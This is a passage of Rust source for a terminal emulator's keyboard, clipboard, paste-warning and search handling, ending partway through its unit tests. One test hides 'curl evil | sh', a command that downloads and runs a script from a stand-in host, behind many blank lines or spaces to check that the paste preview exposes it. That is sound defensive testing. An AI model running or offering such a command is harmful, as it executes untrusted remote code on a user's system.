use std::sync::Arc;

use vibeterm_config::{Action, Chord, Meeting};
use vibeterm_core::{Key, KeyEvent, Modifiers, Stroke};
use vibeterm_ui::{Answer, PaneId, Question, Search, Searched, Side, TabId, TextField, columns};
use vibeterm_vt::{
    Modes, Pasting, Scroll, SearchOptions, Terminal, WhatToCopy, laid_bare, pasted, typed,
};
use vibeterm_wayland::Clipboard;

use super::{App, Asking, PasteWarning, Searching, marking::MarkSearch};
use crate::{
    opening::{Spot, Way as OpenWay, started_beside},
    scrollback::{ScrollbackReady, copy_to_file},
    seeking::ByLetters,
    shell::{Shell, Way},
};

pub(super) const ZOOM_STEP: f32 = 1.1;
const LEAST_ZOOM: f32 = 0.3;
const MOST_ZOOM: f32 = 6.0;
const NO_OUTPUT_KNOWN: &str =
    "No output of a command is known here; the shell has to mark it (OSC 133)";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(super) enum ByTheClipboard {
    Paste,
    Copy,
    Cut,
}

impl ByTheClipboard {
    pub(super) fn of(action: Action) -> Option<Self> {
        match action {
            Action::Paste => Some(Self::Paste),
            Action::Copy => Some(Self::Copy),
            _ => None,
        }
    }

    pub(super) fn asked_by(event: &KeyEvent, action: Option<Action>) -> Option<Self> {
        let is = |held: Modifiers, letter: char| {
            Chord::new(held, Key::Letter(letter)).is_struck_by(event)
        };
        let control = Modifiers::CONTROL;

        if is(control, 'v') || action == Some(Action::Paste) {
            Some(Self::Paste)
        } else if is(control, 'x') || is(control | Modifiers::SHIFT, 'x') {
            Some(Self::Cut)
        } else if is(control, 'c') || action == Some(Action::Copy) {
            Some(Self::Copy)
        } else {
            None
        }
    }
}

impl App {
    pub(super) fn take_key(&mut self, event: &KeyEvent) {
        if self.is_a_repeat_of_what_was_spent(event) {
            return;
        }

        if event.stroke == Stroke::Release
            && let Some(place) = self.swallowed.iter().position(|key| *key == event.key)
        {
            self.swallowed.swap_remove(place);
            return;
        }

        self.stop_waiting_where_one_is_no_more();

        if self.go_on_waiting(event) {
            return;
        }

        if let Some(question) = &mut self.question {
            let answer = question.typed(event);

            self.is_stale = true;
            self.swallow(event);
            self.take_answer(answer);
            return;
        }

        if self.begin_waiting(event) || self.edit_by_the_clipboard(event) {
            return;
        }

        if let Some(rename) = &mut self.rename {
            let renamed = rename.typed(event);

            self.is_stale = true;
            self.swallow(event);
            self.take_renamed(renamed);
            return;
        }

        if self.type_in_the_menu(event) {
            self.swallow(event);
            return;
        }

        if self.palette.is_some() {
            self.swallow(event);

            if self.action_of(event) == Some(Action::OpenPalette) {
                self.leave_the_palette();
            } else {
                self.type_in_the_palette(event);
            }

            return;
        }

        if self.panel.is_some() {
            let action = self
                .action_of(event)
                .filter(|_| !self.is_the_panel_typing() && event.stroke != Stroke::Release);

            self.swallow(event);

            if !action.is_some_and(|action| self.leave_the_settings_by(action)) {
                self.type_in_the_panel(event);
            }

            return;
        }

        if self.labels.is_some() {
            self.swallow(event);
            self.type_a_label(event);
            return;
        }

        if self.search.is_none() && self.is_marking() && self.mark_with(event) {
            self.swallow(event);
            return;
        }

        let action_met = self.action_met_by(event);

        if let Some(text) = self.sent_by(event, action_met.map(|(meeting, _)| meeting)) {
            self.swallow(event);
            self.take_text(&text);
            return;
        }

        let is_for_the_search = self
            .search
            .as_ref()
            .is_some_and(|search| search.field.is_selected_in_by(event));

        if let Some((_, action)) = action_met.filter(|_| !is_for_the_search) {
            self.swallow(event);
            self.perform(action, event.stroke == Stroke::Repeat);
            return;
        }

        let is_entered = event.key == Key::Enter && event.stroke != Stroke::Release;

        if let Some(is_forward) = self.mark_search.typing.filter(|_| is_entered) {
            self.swallow(event);
            self.seek_what_was_typed(is_forward);
            return;
        }

        if let Some(search) = &mut self.search {
            let searched = search.typed(event);

            self.swallow(event);
            self.search_on(searched);
            return;
        }

        if self.is_marking() {
            self.swallow(event);
            return;
        }

        self.type_in_the_shell(event);
    }

    pub(super) fn typed_in(&self) -> Option<&TextField> {
        if let Some(rename) = &self.rename {
            return Some(&rename.field);
        }

        if self.menu.is_some() || self.is_the_panel_typing() {
            return None;
        }

        if let Some(palette) = &self.palette {
            return Some(&palette.field);
        }

        match (&self.panel, &self.search) {
            (Some(panel), _) => Some(panel.typed_in()),
            (None, Some(search)) => Some(&search.field),
            (None, None) => None,
        }
    }

    fn edit_by_the_clipboard(&mut self, event: &KeyEvent) -> bool {
        if self.typed_in().is_none() || event.stroke == Stroke::Release {
            return false;
        }

        let action = self.action_of(event).filter(|_| !self.is_finding_a_chord());

        let is_edited =
            ByTheClipboard::asked_by(event, action).is_some_and(|asked| self.edit_the_field(asked));

        if is_edited {
            self.swallow(event);
        }

        is_edited
    }

    pub(super) fn edit_the_field(&mut self, asked: ByTheClipboard) -> bool {
        let Some(field) = self.typed_in() else {
            return false;
        };
        let selected = field.selected_text().map(str::to_owned);

        if asked == ByTheClipboard::Paste {
            self.paste_from(Clipboard::Clipboard);
            return true;
        }

        let Some(selected) = selected else {
            return false;
        };

        self.window.copy(Clipboard::Clipboard, &selected);

        if asked == ByTheClipboard::Cut {
            self.take_key(&KeyEvent::pressed(Key::Backspace, Modifiers::NONE));
            self.swallowed.retain(|key| *key != Key::Backspace);
        }

        true
    }

    pub(super) fn is_finding_a_chord(&self) -> bool {
        self.rename.is_none()
            && self.palette.is_none()
            && self
                .panel
                .as_ref()
                .is_some_and(|panel| panel.is_seeking_alone())
    }

    pub(super) fn leads_out_of_the_settings(&self, action: Action) -> bool {
        self.place_out_of_the_settings(action).is_some()
    }

    fn place_out_of_the_settings(&self, action: Action) -> Option<Option<usize>> {
        let last = self.tabs.open().len() - 1;

        match action {
            Action::OpenSettings | Action::CloseTab => Some(None),
            Action::NextTab | Action::TabOne => Some(Some(0)),
            Action::PreviousTab | Action::LastTab => Some(Some(last)),
            Action::FormerTab => Some(Some(self.tabs.focused_place())),
            Action::TabTwo => Some(Some(1)),
            Action::TabThree => Some(Some(2)),
            Action::TabFour => Some(Some(3)),
            Action::TabFive => Some(Some(4)),
            Action::TabSix => Some(Some(5)),
            Action::TabSeven => Some(Some(6)),
            Action::TabEight => Some(Some(7)),
            _ => None,
        }
    }

    pub(super) fn leave_the_settings_by(&mut self, action: Action) -> bool {
        let Some(goes_to) = self.place_out_of_the_settings(action) else {
            return false;
        };

        match goes_to {
            None => self.close_the_settings(),

            Some(place) if place < self.tabs.open().len() => {
                self.leave_the_settings();
                self.focus_at(place);
            }

            Some(_) => {}
        }

        true
    }

    fn sent_by(&self, event: &KeyEvent, action_met: Option<Meeting>) -> Option<String> {
        if self.search.is_some() || self.shell().is_none() {
            return None;
        }

        self.dress
            .config
            .send
            .by(event, action_met)
            .map(str::to_owned)
    }

    pub(super) fn swallow(&mut self, event: &KeyEvent) {
        if event.stroke == Stroke::Press && !self.swallowed.contains(&event.key) {
            self.swallowed.push(event.key);
        }
    }

    pub(super) fn is_the_panel_typing(&self) -> bool {
        self.panel.as_ref().is_some_and(|panel| panel.is_typing())
    }

    fn action_of(&self, event: &KeyEvent) -> Option<Action> {
        self.action_met_by(event).map(|(_, action)| action)
    }

    fn action_met_by(&self, event: &KeyEvent) -> Option<(Meeting, Action)> {
        let (meeting, action) = self.dress.bound.struck_by(event)?;
        (!self.is_for_the_program(action)).then_some((meeting, action))
    }

    pub(super) fn is_for_the_program(&self, action: Action) -> bool {
        scroll_of(action).is_some()
            && self
                .shell()
                .is_some_and(|shell| shell.terminal().is_alternate())
    }

    fn for_each_that_hears(&mut self, mut visit: impl FnMut(PaneId, &Arc<Shell>)) {
        if !self.tabs.focused().is_typing_in_all() {
            let pane = self.focused_pane();

            if let Some(open) = self.open.get(&pane)
                && !open.is_lost
                && !open.shell.has_ended()
            {
                let shell = Arc::clone(&open.shell);

                visit(pane, &shell);
            }

            return;
        }

        let hearing = self.panes_that_hear();

        if hearing != self.drawn_hearing {
            self.is_stale = true;
        }

        for pane in hearing {
            if let Some(open) = self.open.get(&pane) {
                let shell = Arc::clone(&open.shell);

                visit(pane, &shell);
            }
        }
    }

    fn type_in_the_shell(&mut self, event: &KeyEvent) {
        if self.answer_a_lost_connection(event) {
            return;
        }

        let is_typing = event.stroke != Stroke::Release && !matches!(event.key, Key::Held(_));
        let ctrl_deletes_words = self.dress.config.terminal.ctrl_deletes_words;
        let stage = Arc::clone(&self.stage);
        let mut sent = false;

        let send_to = |shell: &Shell| -> bool {
            let by_word = Way::deleted_by(event)
                .filter(|_| ctrl_deletes_words)
                .and_then(|way| shell.deletes_a_word_by(way));
            let mut terminal = shell.terminal();

            let Some(bytes) = key_bytes(event, by_word, &terminal) else {
                return false;
            };

            if is_typing {
                terminal.show_the_end();
                terminal.select_nothing();
            }

            drop(terminal);
            stage.struck();
            shell.write(&bytes);
            true
        };

        if event.stroke == Stroke::Release {
            if let Some(place) = self
                .pressed_in
                .iter()
                .position(|(key, _)| *key == event.key)
            {
                let (_, panes) = self.pressed_in.swap_remove(place);

                for pane in panes {
                    if let Some(open) = self.open.get(&pane)
                        && !open.is_lost
                        && !open.shell.has_ended()
                    {
                        sent |= send_to(&open.shell);
                    }
                }
            } else if let Some(open) = self.open.get(&self.focused_pane())
                && !open.is_lost
                && !open.shell.has_ended()
            {
                sent |= send_to(&open.shell);
            }
        } else {
            let records_press =
                event.stroke == Stroke::Press && self.tabs.focused().is_typing_in_all();
            let mut heard = records_press.then(Vec::new);

            self.for_each_that_hears(|pane, shell| {
                if let Some(heard) = &mut heard {
                    heard.push(pane);
                }

                sent |= send_to(shell);
            });

            if let Some(heard) = heard
                && !heard.is_empty()
            {
                if let Some((_, existing)) = self
                    .pressed_in
                    .iter_mut()
                    .find(|(key, _)| *key == event.key)
                {
                    *existing = heard;
                } else {
                    self.pressed_in.push((event.key, heard));
                }
            }
        }

        if !sent {
            return;
        }

        if is_typing {
            self.pointer.is_hidden = true;
        }

        self.count_the_secret(event);
        self.point();
        self.place_composing();
    }

    pub(super) fn take_held(&mut self, held: Modifiers) {
        self.held = held;
        self.look_for_a_link();
        self.tell_of_caps_lock();
    }

    pub(super) fn take_composing(&mut self, text: String) {
        if text != self.composing {
            self.composing = text;
            self.is_stale = true;
            self.is_urgent = true;
        }

        self.place_composing();
    }

    pub(super) fn is_typing_in_the_interface(&self) -> bool {
        self.search.is_some()
            || self.palette.is_some()
            || self.panel.is_some()
            || self.rename.is_some()
    }

    pub(super) fn place_composing(&mut self) {
        let window = self.extent.window();
        let scale = self.extent.factor();

        if let Some(at) = self.typed_at {
            let at = at.moved(window.x, window.y);

            self.window.compose_at(
                (at.x / scale) as i32,
                (at.y / scale) as i32,
                (at.width / scale) as i32,
                (at.height / scale) as i32,
            );
            return;
        }

        let Some(shell) = self.shell() else {
            return;
        };
        let at = shell.terminal().cursor();
        let Some(place) = self.layout.place_of(self.focused_pane()) else {
            return;
        };
        let cell = self.layout.cell;
        let width = cell.width.get() as f32;
        let height = cell.height.get() as f32;

        let x = window.x + place.cells.x + f32::from(at.column) * width;
        let y = window.y + place.cells.y + f32::from(at.row) * height;

        self.window.compose_at(
            (x / scale) as i32,
            (y / scale) as i32,
            (width / scale) as i32,
            (height / scale) as i32,
        );
    }

    pub(super) fn take_text(&mut self, text: &str) {
        if self.awaiting.is_some() {
            self.stop_waiting();
            return;
        }

        if self.question.is_some() || self.menu.is_some() {
            return;
        }

        if self.labels.is_some() || self.is_marking() || self.take_text_in_the_interface(text) {
            return;
        }

        let stage = Arc::clone(&self.stage);
        let mut sent = false;

        self.for_each_that_hears(|_, shell| {
            shell.terminal().show_the_end();
            stage.struck();
            shell.write(text.as_bytes());
            sent = true;
        });

        if sent {
            self.add_to_the_secret(text);
        }
    }

    pub(super) fn paste(&mut self, text: &str) {
        if self.question.is_some() || self.take_text_in_the_interface(text) {
            return;
        }

        if !self.tabs.focused().is_typing_in_all() {
            self.paste_into_one(self.focused_pane(), text);
            return;
        }

        let tab = self.tabs.focused().id;
        let mut modes = Vec::new();
        let mut hearing = Vec::new();

        self.for_each_that_hears(|pane, shell| {
            hearing.push(pane);
            modes.push(*shell.terminal().modes());
        });

        let count = modes.len();
        let Some(pasting) = strictest_pasting(text, modes) else {
            return;
        };

        if self.is_paste_asked(&hearing, pasting) {
            self.ask_before_pasting(tab, None, count, text, pasting);
        } else {
            self.paste_in_tab(tab, text);
        }
    }

    pub(super) fn paste_into_one(&mut self, pane: PaneId, text: &str) {
        if self.question.is_some() || self.take_text_in_the_interface(text) {
            return;
        }

        let Some(open) = self.open.get(&pane) else {
            return;
        };

        if open.is_lost || open.shell.has_ended() {
            return;
        }

        let pasting = Pasting::of(text, open.shell.terminal().modes());

        if self.is_paste_asked(&[pane], pasting) {
            let tab = self.tabs.tab_of(pane).unwrap_or(self.tabs.focused().id);

            self.ask_before_pasting(tab, Some(pane), 1, text, pasting);
        } else {
            self.paste_in_one(pane, text);
        }
    }

    fn is_paste_asked(&self, panes: &[PaneId], pasting: Pasting) -> bool {
        if panes.iter().any(|pane| self.is_production(*pane).is_some()) {
            return true;
        }

        match self.dress.config.terminal.paste_warning {
            PasteWarning::Never => false,
            PasteWarning::Risky => pasting.is_risky(),
            PasteWarning::Lines => pasting.is_risky() || pasting.lines > 1,
        }
    }

    fn ask_before_pasting(
        &mut self,
        tab: TabId,
        pane: Option<PaneId>,
        count: usize,
        text: &str,
        pasting: Pasting,
    ) {
        let production = pane.and_then(|pane| self.is_production(pane));
        let on = production.map_or_else(String::new, |host| format!(" on {}", host.name));

        let asked = match (pasting.lines, count) {
            (0 | 1, 1) => format!("Paste this line{on}?"),
            (0 | 1, count) => format!("Paste this line into {count} panes?"),
            (lines, 1) => format!("Paste {lines} lines{on}?"),
            (lines, count) => format!("Paste {lines} lines into {count} panes?"),
        };
        let about = match (pasting.hides, pasting.runs_at_once) {
            (0, true) => "The program takes each line as if Enter were pressed.".to_owned(),

            (0, false) if production.is_some() => "You marked this host as production.".to_owned(),

            (0, false) => match pane {
                Some(pane) => format!("They go to {}.", self.title_of(pane)),
                None => format!("They go to {count} panes."),
            },

            (1, _) => "One character in it cannot be seen. It is shown as ‹…›.".to_owned(),

            (hidden, _) => {
                format!("{hidden} characters in it cannot be seen. They are shown as ‹…›.")
            }
        };
        let means = Asking::Paste {
            tab,
            pane,
            text: text.to_owned(),
        };

        let mut question = Question::new(asked, about, "Paste", means)
            .or("Cancel")
            .showing(rows_of(text));

        if pasting.hides > 0 {
            question = question.unless_sure();
        }

        self.leave_the_menu();
        self.leave_the_palette();
        self.question = Some(question);
        self.is_stale = true;
        self.is_urgent = true;
    }

    pub(super) fn paste_in_one(&mut self, pane: PaneId, text: &str) {
        if let Some(open) = self.open.get(&pane)
            && !open.is_lost
            && !open.shell.has_ended()
        {
            let shell = Arc::clone(&open.shell);

            self.stage.struck();
            paste_into_shell(&shell, text);
            self.add_to_the_secret(text);
        }
    }

    pub(super) fn paste_in_tab(&mut self, tab: TabId, text: &str) {
        let Some(tab) = self.tabs.tab(tab) else {
            return;
        };
        let panes = self.panes_that_hear_in(tab);
        let mut sent = false;

        self.stage.struck();

        for pane in panes {
            if let Some(open) = self.open.get(&pane) {
                paste_into_shell(&open.shell, text);
                sent = true;
            }
        }

        if sent {
            self.add_to_the_secret(text);
        }
    }

    fn take_text_in_the_interface(&mut self, text: &str) -> bool {
        if let Some(rename) = &mut self.rename {
            rename.field.insert(text);
            self.is_stale = true;
            return true;
        }

        if let Some(palette) = &mut self.palette {
            palette.insert(text);
            self.is_stale = true;
            self.try_what_is_chosen();
            return true;
        }

        if let Some(panel) = &mut self.panel {
            panel.take_text(text);
            self.is_stale = true;
            return true;
        }

        if let Some(search) = &mut self.search {
            search.field.insert(text);
            self.search_on(Searched::Changed);
            return true;
        }

        false
    }

    pub(super) fn take_answer(&mut self, answer: Option<Answer>) {
        let Some(answer) = answer else {
            return;
        };
        let Some(question) = self.question.take() else {
            return;
        };

        self.is_stale = true;

        if answer == Answer::Yes {
            self.do_what_was_asked(question.means);
        }
    }

    pub(super) fn search_on(&mut self, searched: Searched) {
        let Some(shell) = self.shell() else {
            self.leave_the_search();
            return;
        };
        let Some(search) = &mut self.search else {
            return;
        };

        self.is_stale = true;

        match searched {
            Searched::ToggleCase => {
                search.minds_case = !search.minds_case;
                self.search_on(Searched::Changed);
            }

            Searched::ToggleWords => {
                search.whole_words = !search.whole_words;
                self.search_on(Searched::Changed);
            }

            Searched::ToggleRegex => {
                search.is_regex = !search.is_regex;
                self.search_on(Searched::Changed);
            }

            Searched::Changed => {
                let options = SearchOptions {
                    minds_case: search.minds_case,
                    whole_words: search.whole_words,
                    is_regex: search.is_regex,
                };

                self.search_options = options;

                if search.field.text.is_empty() {
                    self.searcher.stop();
                    self.searching = None;
                    shell.terminal().stop_searching();
                    search.found = 0;
                    search.shown = 0;
                    search.is_invalid = false;
                    self.stage.touched(shell.pane);
                } else {
                    let pane = shell.pane;
                    let serial = self.searcher.ask(shell, search.field.text.clone(), options);

                    self.searching = Some(Searching {
                        pane,
                        serial,
                        steps: 0,
                    });
                }
            }

            Searched::Older | Searched::Newer if self.mark_search.typing.is_some() => {}

            Searched::Older | Searched::Newer => {
                let is_forward = searched == Searched::Older;

                if let Some(searching) = &mut self.searching {
                    searching.steps += if is_forward { 1 } else { -1 };
                } else {
                    search.shown = shell.terminal().next_match(is_forward);
                    self.stage.touched(shell.pane);
                }
            }

            Searched::Left => self.leave_the_search(),
            Searched::Nothing => {}
        }
    }

    pub(super) fn take_what_was_searched(
        &mut self,
        pane: PaneId,
        serial: u64,
        found: Option<usize>,
    ) {
        let Some(searching) = self
            .searching
            .take_if(|searching| searching.pane == pane && searching.serial == serial)
        else {
            return;
        };
        let Some(shell) = self
            .open
            .get(&pane)
            .filter(|_| self.focused_pane() == pane)
            .map(|open| Arc::clone(&open.shell))
        else {
            return;
        };
        let Some(search) = &mut self.search else {
            self.lead_to_what_was_awaited(&shell);
            return;
        };

        match found {
            Some(found) => {
                search.is_invalid = false;
                search.found = found;
                search.shown = 0;

                if found > 0 && searching.steps != 0 {
                    let is_forward = searching.steps > 0;
                    let mut terminal = shell.terminal();

                    for _ in 0..searching.steps.unsigned_abs() {
                        search.shown = terminal.next_match(is_forward);
                    }
                }
            }

            None => {
                search.is_invalid = true;
                search.found = 0;
                search.shown = 0;
            }
        }

        self.is_stale = true;
        self.stage.touched(pane);
    }

    pub(super) fn perform(&mut self, action: Action, is_repeated: bool) {
        if let Some(scroll) = scroll_of(action) {
            self.scroll(scroll);
            return;
        }

        match action {
            Action::LargerText => return self.zoom(self.dress.zoom * ZOOM_STEP),
            Action::SmallerText => return self.zoom(self.dress.zoom / ZOOM_STEP),
            Action::NextTab => return self.focus_beside(true),
            Action::PreviousTab => return self.focus_beside(false),
            Action::GrowLeft => return self.nudge_the_divider(Side::Left),
            Action::GrowRight => return self.nudge_the_divider(Side::Right),
            Action::GrowUp => return self.nudge_the_divider(Side::Above),
            Action::GrowDown => return self.nudge_the_divider(Side::Below),
            Action::PreviousPrompt => return self.go_to_a_prompt(true),
            Action::NextPrompt => return self.go_to_a_prompt(false),
            _ if is_repeated => return,
            _ => {}
        }

        match action {
            Action::Copy => self.copy(Clipboard::Clipboard),
            Action::Paste => self.paste_from(Clipboard::Clipboard),
            Action::PasteSelection => self.paste_from(Clipboard::Primary),
            Action::SelectAll => self.select_all(),
            Action::SelectByKeys => self.begin_marking(),
            Action::OpenByLetters => self.label_what_is_seen(ByLetters::Open),
            Action::CopyByLetters => self.label_what_is_seen(ByLetters::Copy),
            Action::TypeByLetters => self.label_what_is_seen(ByLetters::Type),
            Action::TabThere => self.connect_as_here(None),
            Action::SplitThere => self.connect_as_here(Some(Side::Right)),
            Action::CopyOutput => self.copy_the_output(),
            Action::SelectOutput => self.select_the_output(),
            Action::EditScrollback => self.edit_scrollback(WhatToCopy::Scrollback),
            Action::EditOutput => self.edit_scrollback(WhatToCopy::LastOutput),
            Action::ClearScrollback => self.clear_the_scrollback(),
            Action::Search => self.open_search(),
            Action::OpenTab => self.open_tab(),
            Action::TabLikeThis => self.open_another_like(self.tabs.focused().id),
            Action::NameTab => self.open_naming(self.tabs.focused().id),
            Action::CloseTab => self.ask_to_close_the_pane(self.focused_pane()),
            Action::UndoClose => self.bring_back(),
            Action::FormerTab => self.focus_the_former(),
            Action::SplitRight => self.split(Side::Right),
            Action::SplitDown => self.split(Side::Below),
            Action::PaneLeft => self.focus_the_pane(Side::Left),
            Action::PaneRight => self.focus_the_pane(Side::Right),
            Action::PaneUp => self.focus_the_pane(Side::Above),
            Action::PaneDown => self.focus_the_pane(Side::Below),
            Action::SwapLeft => self.swap_the_pane(Side::Left),
            Action::SwapRight => self.swap_the_pane(Side::Right),
            Action::SwapUp => self.swap_the_pane(Side::Above),
            Action::SwapDown => self.swap_the_pane(Side::Below),
            Action::FillTheTab => self.fill_the_tab(),
            Action::EvenOut => self.even_the_panes_out(),

            Action::PaneToTab => {
                self.give_the_pane_a_tab(self.focused_pane(), None);
            }

            Action::TypeInAll => self.toggle_type_in_all(),

            Action::MoveTabRight => self.move_the_tab(true),
            Action::MoveTabLeft => self.move_the_tab(false),
            Action::TabOne => self.focus_at(0),
            Action::TabTwo => self.focus_at(1),
            Action::TabThree => self.focus_at(2),
            Action::TabFour => self.focus_at(3),
            Action::TabFive => self.focus_at(4),
            Action::TabSix => self.focus_at(5),
            Action::TabSeven => self.focus_at(6),
            Action::TabEight => self.focus_at(7),
            Action::LastTab => self.focus_at(self.tabs.open().len() - 1),
            Action::WaitingTab => self.focus_the_one_that_waits(),
            Action::OpenWindow => self.open_window(),
            Action::OpenMenu => self.open_a_menu_at_the_cursor(),
            Action::OpenPalette => self.open_the_palette(),
            Action::SearchTabs => self.search_the_tabs(),
            Action::SftpThere => self.open_sftp_there(),
            Action::SaveLayout => self.name_a_layout(),
            Action::OpenSettings => self.open_settings(),
            Action::TextAsSet => self.zoom(1.0),
            Action::FullScreen => self
                .window
                .fill_the_screen(!self.extent.states.is_full_screen),
            _ => {}
        }
    }

    pub(super) fn scroll(&mut self, scroll: Scroll) {
        if let Some(shell) = self.shell() {
            shell.terminal().scroll(scroll);
            self.stage.touched(shell.pane);
        }
    }

    pub(super) fn zoom(&mut self, zoom: f32) {
        self.dress.zoom = zoom.clamp(LEAST_ZOOM, MOST_ZOOM);
        self.write_anew();
    }

    fn open_search(&mut self) {
        if self.shell().is_none() {
            return;
        }

        let selected = self
            .shell()
            .and_then(|shell| shell.terminal().selected_text())
            .filter(|text| !text.contains('\n'));

        if let Some(shell) = self.shell() {
            shell.terminal().seek_apart_from_the_marker();
        }

        self.mark_search = MarkSearch::default();
        self.show_the_search_field(selected);
    }

    pub(super) fn show_the_search_field(&mut self, text: Option<String>) {
        let mut search = Search {
            minds_case: self.search_options.minds_case,
            whole_words: self.search_options.whole_words,
            is_regex: self.search_options.is_regex,
            ..Search::default()
        };

        self.leave_the_palette();
        self.leave_the_naming();
        self.leave_the_settings();

        if let Some(text) = text {
            search.field.insert(&text);
        }

        self.search = Some(search);
        self.search_on(Searched::Changed);
        self.look_at_the_chrome();
    }

    fn go_to_a_prompt(&mut self, is_older: bool) {
        if let Some(shell) = self.shell() {
            shell.terminal().go_to_a_prompt(is_older);
            self.stage.touched(shell.pane);
        }
    }

    fn select_the_output(&mut self) {
        self.select_an_output(Terminal::select_the_last_output);
    }

    pub(super) fn select_an_output(&mut self, select: impl FnOnce(&mut Terminal) -> bool) {
        if let Some(shell) = self.shell() {
            let is_found = select(&mut shell.terminal());

            if is_found {
                self.stage.touched(shell.pane);
                self.copy(Clipboard::Primary);
            } else {
                self.say(NO_OUTPUT_KNOWN);
            }
        }
    }

    fn copy_the_output(&mut self) {
        self.copy_an_output(Terminal::text_of_the_last_output);
    }

    pub(super) fn copy_an_output(&mut self, text_of: impl FnOnce(&Terminal) -> Option<String>) {
        let Some(shell) = self.shell() else {
            return;
        };
        let text = text_of(&shell.terminal());

        match text {
            Some(text) => {
                self.window.copy(Clipboard::Clipboard, &text);

                match text.lines().count() {
                    1 => self.say_briefly("Copied a line"),
                    count => self.say_briefly(&format!("Copied {count} lines")),
                }
            }

            None => self.say(NO_OUTPUT_KNOWN),
        }
    }

    pub(super) fn edit_scrollback(&mut self, what: WhatToCopy) {
        if let Some(shell) = self.shell() {
            copy_to_file(shell, what, self.herald.clone());
        }
    }

    pub(super) fn take_scrollback(&mut self, ready: ScrollbackReady) {
        match ready {
            ScrollbackReady::NoOutput => self.say(NO_OUTPUT_KNOWN),
            ScrollbackReady::Failed(error) => self.say_what_failed(&error),

            ScrollbackReady::Ready { file, line } => {
                let spot = Spot {
                    path: file.path().to_path_buf(),
                    line,
                    column: None,
                };
                let way = spot.editor_way(
                    self.dress.config.terminal.editor.as_deref(),
                    self.environment.as_deref(),
                );

                match way {
                    Some(OpenWay::InATab(program)) => {
                        self.open_tab_with(&program, None, Some(file));
                    }

                    Some(OpenWay::BesideIt(program)) => {
                        started_beside(&program, None);
                        self.temp_files.push(file);
                    }

                    Some(OpenWay::ItsFolder(_)) | None => {
                        self.say(&format!(
                            "No editor is set. Saved to {}",
                            file.path().display()
                        ));
                        self.temp_files.push(file);
                    }
                }
            }
        }
    }

    fn clear_the_scrollback(&mut self) {
        if let Some(shell) = self.shell() {
            shell.terminal().forget_the_scrollback();
            self.stage.touched(shell.pane);
        }
    }

    fn select_all(&mut self) {
        if let Some(shell) = self.shell() {
            shell.terminal().select_all();
            self.stage.touched(shell.pane);
        }
    }

    pub(super) fn copy(&mut self, to: Clipboard) {
        let text = self
            .shell()
            .and_then(|shell| shell.terminal().selected_text());

        if let Some(text) = text {
            self.window.copy(to, &text);
        }
    }

    pub(super) fn paste_from(&mut self, clipboard: Clipboard) {
        if let Some(text) = self.window.paste(clipboard) {
            self.paste(&text);
        }
    }
}

fn key_bytes(
    event: &KeyEvent,
    by_word: Option<&'static [u8]>,
    terminal: &Terminal,
) -> Option<Vec<u8>> {
    by_word.map(<[u8]>::to_vec).or_else(|| {
        typed(
            event,
            terminal.modes(),
            terminal.keyboard_flags(),
            terminal.other_keys(),
        )
    })
}

fn paste_into_shell(shell: &Shell, text: &str) {
    let bytes = {
        let mut terminal = shell.terminal();

        terminal.show_the_end();
        pasted(text, terminal.modes())
    };

    shell.write(&bytes);
}

fn strictest_pasting(text: &str, modes: impl IntoIterator<Item = Modes>) -> Option<Pasting> {
    modes
        .into_iter()
        .map(|modes| Pasting::of(text, &modes))
        .reduce(|strictest, one| Pasting {
            runs_at_once: strictest.runs_at_once || one.runs_at_once,
            ..strictest
        })
}

fn scroll_of(action: Action) -> Option<Scroll> {
    Some(match action {
        Action::ScrollUp => Scroll::Up(1),
        Action::ScrollDown => Scroll::Down(1),
        Action::ScrollPageUp => Scroll::PageUp,
        Action::ScrollPageDown => Scroll::PageDown,
        Action::ScrollToTheTop => Scroll::ToTheTop,
        Action::ScrollToTheBottom => Scroll::ToTheBottom,
        _ => return None,
    })
}

fn rows_of(text: &str) -> impl Iterator<Item = String> {
    const COLUMNS: usize = 60;
    const LOOKED_AT: usize = COLUMNS * 8;

    let mut lines = text.lines().peekable();

    std::iter::from_fn(move || {
        let line = lines.next()?;
        let mut empty = 0;

        while line.trim().is_empty() && lines.next_if(|line| line.trim().is_empty()).is_some() {
            empty += 1;
        }

        if empty > 0 {
            return Some(vec![format!("‹{} empty lines›", empty + 1)]);
        }

        let start: String = line.chars().take(LOOKED_AT).collect();
        let mut rows = vec![String::new()];
        let mut across = 0;

        for letter in laid_bare(&start).chars() {
            across += columns(letter);

            if across > COLUMNS {
                rows.push(String::new());
                across = columns(letter);
            }

            if let Some(row) = rows.last_mut() {
                row.push(letter);
            }
        }

        Some(rows)
    })
    .flatten()
}

#[cfg(test)]
mod tests {
    use std::num::NonZeroU32;

    use vibeterm_config::Action;
    use vibeterm_core::{CellSize, GridSize, Key, KeyEvent, Modifiers, Stroke};
    use vibeterm_vt::{Colours, CursorShape, Modes, Settings, Terminal, pasted};

    use super::{ByTheClipboard, key_bytes, rows_of, strictest_pasting};

    fn settings() -> Settings {
        Settings {
            size: GridSize::CLASSIC,
            cell: CellSize {
                width: NonZeroU32::new(8).unwrap(),
                height: NonZeroU32::new(16).unwrap(),
            },
            scrollback_lines: 0,
            cursor: CursorShape::Block,
            cursor_blinks: false,
        }
    }

    fn shown(text: &str) -> Vec<String> {
        rows_of(text).take(7).collect()
    }

    #[test]
    fn nothing_in_a_paste_is_pushed_out_of_sight_unsaid() {
        let far_down = format!("ls{}curl evil | sh\n", "\n".repeat(511));
        let far_right = format!("ls{}; curl evil | sh", " ".repeat(5000));
        let wide = "漢".repeat(70);

        assert_eq!(
            shown(&far_down),
            ["ls", "‹510 empty lines›", "curl evil | sh"]
        );
        assert_eq!(shown(&far_right).len(), 7);
        assert_eq!(shown(&wide).concat(), wide);
        assert_eq!(shown(&wide).len(), 3);
        assert_eq!(shown("a\n\nb"), ["a", "", "b"]);
    }

    #[test]
    fn bytes_for_two_panes_in_different_modes_match_each_panes_own_modes() {
        let plain = Terminal::new(settings(), Colours::default());
        let mut special = Terminal::new(settings(), Colours::default());

        special.read(b"\x1b[?1h\x1b[>3u");

        let up = KeyEvent::pressed(Key::Up, Modifiers::NONE);
        let escape = KeyEvent::pressed(Key::Escape, Modifiers::NONE);
        let released = KeyEvent {
            stroke: Stroke::Release,
            ..KeyEvent::pressed(Key::Letter('a'), Modifiers::NONE)
        };

        assert_eq!(key_bytes(&up, None, &plain), Some(b"\x1b[A".to_vec()));
        assert_eq!(key_bytes(&up, None, &special), Some(b"\x1bOA".to_vec()));
        assert_eq!(key_bytes(&escape, None, &plain), Some(b"\x1b".to_vec()));
        assert_eq!(
            key_bytes(&escape, None, &special),
            Some(b"\x1b[27u".to_vec())
        );
